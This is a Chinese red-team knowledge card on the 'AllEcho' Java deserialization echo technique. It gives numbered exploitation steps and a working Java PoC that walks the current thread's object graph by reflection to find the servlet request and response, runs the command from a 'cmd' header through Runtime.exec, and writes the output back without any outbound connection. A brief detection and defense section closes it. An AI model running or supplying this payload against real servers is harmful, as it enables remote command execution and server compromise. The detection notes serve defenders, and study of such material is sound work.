---
id: web-java-deserialization-allecho-depth-reflect-request-response-echo
title: AllEcho 通用回显：从当前线程深度反射（≤50 层）遍历非静态字段定位 Request/Response 并写回命令输出
type: scenario
domain: web
path: web/java/deserialization
technique: allecho-thread-depth-reflection-request-response-echo
aliases:
- AllEcho
- 通用回显
- 深度反射找 Request
- 遍历线程字段回显
- 不出网通用回显
- find Request Response reflection
tags:
- java
- deserialization
- echo
- reflection
- no-egress
- memshell
- all-echo
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V848
  verified_at: '2026-11-16T06:49:56+08:00'
  notes: 已对照原文与全部5图核对：AllEcho 章节 Find(start,depth)/proc 代码逐行对照一致（max_depth=50、跳过 static、数组非基本类型展开、isSkiped 跳过 java.lang、ReqC/RespC isAssignableFrom、req.getHeader("cmd") 非空才接受、Runtime.exec+Scanner+resp.getWriter，原文打印固定串 Test by fnmsd 已在卡内注明）。图01 Acceptor 持有 endpoint 与原文『Acceptor 也可获取 RequestInfo』论述一致。dedup复核：与 Tomcat8 RequestInfo 定向链、SpringEcho、Netty/Resin 等为related非同链；dup-scan无pair。原文无版本区间。未验证点：未在目标环境复跑；原文未给 isSkiped 具体实现。
---

## 一句话结论

AllEcho 不依赖 Tomcat/Spring 的特定 API：从 `Thread.currentThread()` 出发，深度优先反射遍历对象的非静态字段（数组且元素非基本类型则展开），跳过 static 字段与已处理的 `java.lang` 对象，深度上限 50；一旦在对象图里找到 `HttpServletRequest`/`HttpServletResponse`，就执行请求头中的命令并把输出写回响应——适用于无法确定容器类型或多个回显链都不可用时的通用不出网回显。

## 原理

- **request/response 一定挂在当前线程可达的对象图里**：Web 容器处理请求时会把请求/响应对象放进 FilterChain、Processor、Context 或 ThreadLocal 等结构，这些结构都被当前处理线程强引用；因此从 `Thread.currentThread()` 出发做深度遍历，理论上能找到它们。
- **深度反射搜索**：`Find(start, depth)` 对每个对象的 `getDeclaredFields()` 逐个 `setAccessible(true)`，跳过 static 字段（避免遍历到类级单例导致搜索爆炸），读取非静态字段值；若值是数组且组件类型不是基本类型，则遍历数组元素，否则把对象交给 `proc` 检查。
- **类型判断与命中条件**：`proc` 用 `HttpServletRequest.class.isAssignableFrom` / `HttpServletResponse.class.isAssignableFrom` 判断类型；为了不误写其他请求，只有 request 带有约定的命令头（如 `cmd`）时才接受该 request；当 request 与 response 都找到后，`Runtime.exec` 执行命令、`Scanner` 读取输出并 `resp.getWriter().print`，随后停止搜索。
- **跳过已处理对象**：`isSkiped` 跳过 `java.lang` 下已处理过的对象，避免在字符串/包装类等无意义对象上递归；每个节点仍会递归 `Find(obj, depth+1)`，因此同一对象可能被多次访问，深度上限（默认 50）是控制开销与环遍历的关键。
- **为什么比定向回显慢但更通用**：Tomcat 的 RequestInfo 链、Spring 的 RequestContextHolder 都依赖具体容器/框架；AllEcho 只要对象图里有 request/response 就能找到，代价是反射调用量大、易被 RASP/反射监控发现，且在超大对象图上有性能开销。
- **成立条件**：代码执行点位于处理请求的线程，且 request/response 在该线程的对象图中（常规 Web 请求满足）；搜索深度足以覆盖到持有者（默认 50 层通常足够）。

## 触发条件

- 已获得 Java 代码执行（反序列化、表达式注入、内存马等），执行点在 HTTP 请求处理线程内。
- 目标不出网或需要即时回显，且不确定容器/框架类型，或已知的定向回显链（Tomcat RequestInfo、SpringEcho）不可用。
- 载荷能携带自定义类字节码（如 TemplatesImpl），且类中可实现深度反射搜索逻辑。
- 反射未被模块化/安全管理器/RASP 严格限制。

## 利用步骤

1. 把 AllEcho 逻辑写进恶意字节码（TemplatesImpl 的 `_bytecodes` 等），入口接收请求头中的命令（如 `cmd`）。
2. 运行时从 `Thread.currentThread()` 开始 `Find(thread, 0)`，对每个对象的非静态字段递归；数组且非基本类型时逐元素检查。
3. `proc` 中分别记录第一个带命令头的 `HttpServletRequest` 与任意 `HttpServletResponse`。
4. 两者都拿到后执行命令：`Runtime.getRuntime().exec(cmd)`，用 `Scanner` 读取标准输出，`resp.getWriter().print(...)` 写回响应。
5. 访问触发页面，请求头带 `cmd: id`，从响应体读取命令结果；若未命中，适当增大深度上限或调整起始对象（如 `Thread.getAllStackTraces()` 中的线程）。

## PoC

```java
// 深度反射遍历（省略异常与全部 import）
static int max_depth = 50;
static HttpServletRequest req;
static HttpServletResponse resp;

static void Find(Object start, int depth) {
    if (depth > max_depth || (req != null && resp != null)) return;
    Class<?> n = start.getClass();
    do {
        for (java.lang.reflect.Field f : n.getDeclaredFields()) {
            f.setAccessible(true);
            Object obj = null;
            try {
                if (java.lang.reflect.Modifier.isStatic(f.getModifiers())) {
                    // 跳过 static 字段
                } else {
                    obj = f.get(start);
                }
                if (obj != null) {
                    if (!obj.getClass().isArray()) {
                        proc(obj, depth);
                    } else if (!obj.getClass().getComponentType().isPrimitive()) {
                        for (Object o : (Object[]) obj) {
                            proc(o, depth);
                        }
                    }
                }
            } catch (Exception ignored) {}
        }
    } while ((n = n.getSuperclass()) != null);
}

static void proc(Object obj, int depth) {
    if (depth > max_depth || (req != null && resp != null)) return;
    if (!isSkiped(obj)) {
        if (req == null && HttpServletRequest.class.isAssignableFrom(obj.getClass())) {
            req = (HttpServletRequest) obj;
            if (req.getHeader("cmd") == null) req = null;  // 只认带命令的请求
        } else if (resp == null && HttpServletResponse.class.isAssignableFrom(obj.getClass())) {
            resp = (HttpServletResponse) obj;
        }
        if (req != null && resp != null) {
            try {
                PrintWriter os = resp.getWriter();
                Process proc = Runtime.getRuntime().exec(req.getHeader("cmd"));
                proc.waitFor();
                Scanner scanner = new Scanner(proc.getInputStream()).useDelimiter("\\A");
                os.print(scanner.hasNext() ? scanner.next() : "");
                os.flush();
            } catch (Exception ignored) {}
            return;
        }
        Find(obj, depth + 1);
    }
}
```

说明：原文代码在 `proc` 中找到 request/response 后写入固定测试串并执行 `req.getHeader("cmd")`；`isSkiped` 用于跳过已处理的 `java.lang` 对象，具体实现按工具源码。

## 变体与关联

- 与 [[web-java-component-tomcat8-echo-chain-requestgroupinfo-getnote-writer]] 的对比：该卡走 Tomcat 定向链（Acceptor→NioEndpoint→RequestGroupInfo→RequestInfo→getNote(1)），速度快、路径固定；本卡走线程对象图深度搜索，跨容器但反射量大。
- 与 [[web-java-deserialization-cookie-userinfo-cc8-springecho]] 的对比：SpringEcho 用 `RequestContextHolder` 取上下文，要求 Spring 环境；本卡不依赖框架 API。
- 与 [[java-memshell-thread-object-graph-field-search]] 的对比：该卡是离线/在线用 java-object-searcher 按字段名 BFS 定位框架注册表，用来写内存马；本卡是在载荷内实现深度搜索直接找 request/response 做回显，目的与产出不同。
- 变体：调整深度上限、跳过包名前缀、用 `Thread.getAllStackTraces()` 多线程搜索；与 LastServicedRequest、Tomcat RequestInfo 等定向链按环境择优使用。
- 边界：对象图过大导致超时/CPU 开销；RASP 监控大量 `getDeclaredField`/`setAccessible`；request/response 不在当前线程可达图内（异步/线程切换）时搜索失败。

## 检测与防御

- 检测：短时间内对大量类调用 `getDeclaredFields`/`setAccessible` 并读取字段（反射风暴）；响应中出现命令输出或异常；请求头出现 `cmd` 等回显控制字段。
- 防御：部署 RASP/Java Agent 监控反射与 `Runtime.exec`；限制反序列化入口与类白名单；模块化/强封装提高深层反射成本；对内存马与异常反射做定期排查。
- 红队注意：搜索可能遍历到其他请求的 response，务必只接受带自定义命令头的 request，避免把结果写到无关响应；控制深度与跳过包名以降低开销。
